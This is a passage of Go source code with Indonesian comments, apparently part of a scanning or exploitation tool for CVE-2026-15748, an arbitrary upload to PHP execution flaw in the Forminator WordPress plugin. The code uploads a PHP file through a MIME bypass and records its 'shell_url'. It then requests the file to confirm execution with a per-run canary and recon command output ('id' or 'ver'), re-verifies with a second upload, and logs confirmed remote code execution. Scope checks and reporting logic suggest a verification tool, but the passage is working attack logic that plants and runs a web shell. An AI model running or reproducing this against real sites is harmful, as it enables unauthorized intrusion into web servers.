			note("anggaran request habis sebelum tulis teramati — cakupan terbatas")
		} else {
			note("tidak ada file yang muncul di media library — tulis tidak teramati (mime bypass/use_library bisa dimatikan)")
		}
		return finish()
	}
	oc.result.Bypass = att.bypass.mimeKey + " (." + att.bypass.ext + ")"
	oc.result.ShellURL = att.shellURL
	oc.counters["upload_written"]++
	// Baris write_confirmed hanya untuk hasil akhir "tertulis tapi tidak
	// dieksekusi"; RCE mengeluarkan baris confirmed + cmd_output supaya
	// satu target tidak dilaporkan dua kali dengan bobot berbeda.
	writeOnly := func(reason string) forminatorOutcome {
		oc.result.State = "write_confirmed"
		oc.counters["write_confirmed"]++
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "write_confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("file .%s tertulis di %s — %s", att.bypass.ext, att.shellURL, reason)),
			Extra:  extraJSON(map[string]any{"shell_url": att.shellURL, "bypass": oc.result.Bypass}),
		})
		return finish()
	}
	if !att.fetchable {
		return writeOnly("source_url menunjuk host lain; URL tidak diambil (batas scope)")
	}

	// ---- Eksekusi (canary pertama) ------------------------------------
	body, st, hit := forminatorExec(ctx, c, att.shellURL, att.canary, &used)
	if !hit {
		if strings.Contains(body, "<?php") {
			return writeOnly(fmt.Sprintf("file disajikan sebagai SOURCE (status %d), PHP tidak dieksekusi (uploads .htaccess aktif)", st))
		}
		return writeOnly(fmt.Sprintf("respons eksekusi tidak memuat canary+output recon (status %d)", st))
	}

	// ---- Verifikasi: canary KEDUA (tulis + cari + eksekusi ulang) -----
	verified := false
	verifyBody := ""
	if att2, ok := forminatorWriteOnce(ctx, c, &f, target, wpRoot, ajaxURL, att.bypass, &nonceRefreshed, &used); ok && att2.fetchable && att2.canary != att.canary {
		if vb, _, vhit := forminatorExec(ctx, c, att2.shellURL, att2.canary, &used); vhit {
			verified = true
			verifyBody = vb
			oc.result.ShellURL = att2.shellURL
		}
	}
	if !verified {
		oc.counters["unverified_hits"]++
		return writeOnly("eksekusi terlihat pada canary pertama tapi verifikasi canary kedua gagal — RCE tidak dilaporkan")
	}

	oc.result.State = "confirmed"
	oc.result.Evidence = fmt.Sprintf("canary per-run + output perintah recon di file yang dieksekusi; diverifikasi canary KEDUA (%s)", oc.result.ShellURL)
	oc.result.Preview = forminatorPreview(verifyBody)
	oc.counters["confirmed"]++
	oc.rows = append(oc.rows, registry.Row{
		Target: target, State: "confirmed",
		Detail: sanitizeDetail(fmt.Sprintf("CVE-2026-15748: upload arbitrer → eksekusi PHP (%s, form=%s field=%s)", oc.result.Bypass, f.formID, f.upload)),
		Extra:  extraJSON(map[string]any{"cve": "CVE-2026-15748", "shell_url": oc.result.ShellURL, "bypass": oc.result.Bypass}),
	})
	oc.counters["cmd_output"]++
	cmdLabel := "id"
	if !cmdHasIDOutput(verifyBody) && cmdHasVerOutput(verifyBody) {
		cmdLabel = "ver"
	}
	oc.rows = append(oc.rows, registry.Row{
		Target: target, State: "cmd_output",
		Detail: sanitizeDetail(oc.result.Preview),
		Extra:  extraJSON(map[string]any{"command": cmdLabel, "preview": oc.result.Preview}),
	})
	return finish()
}
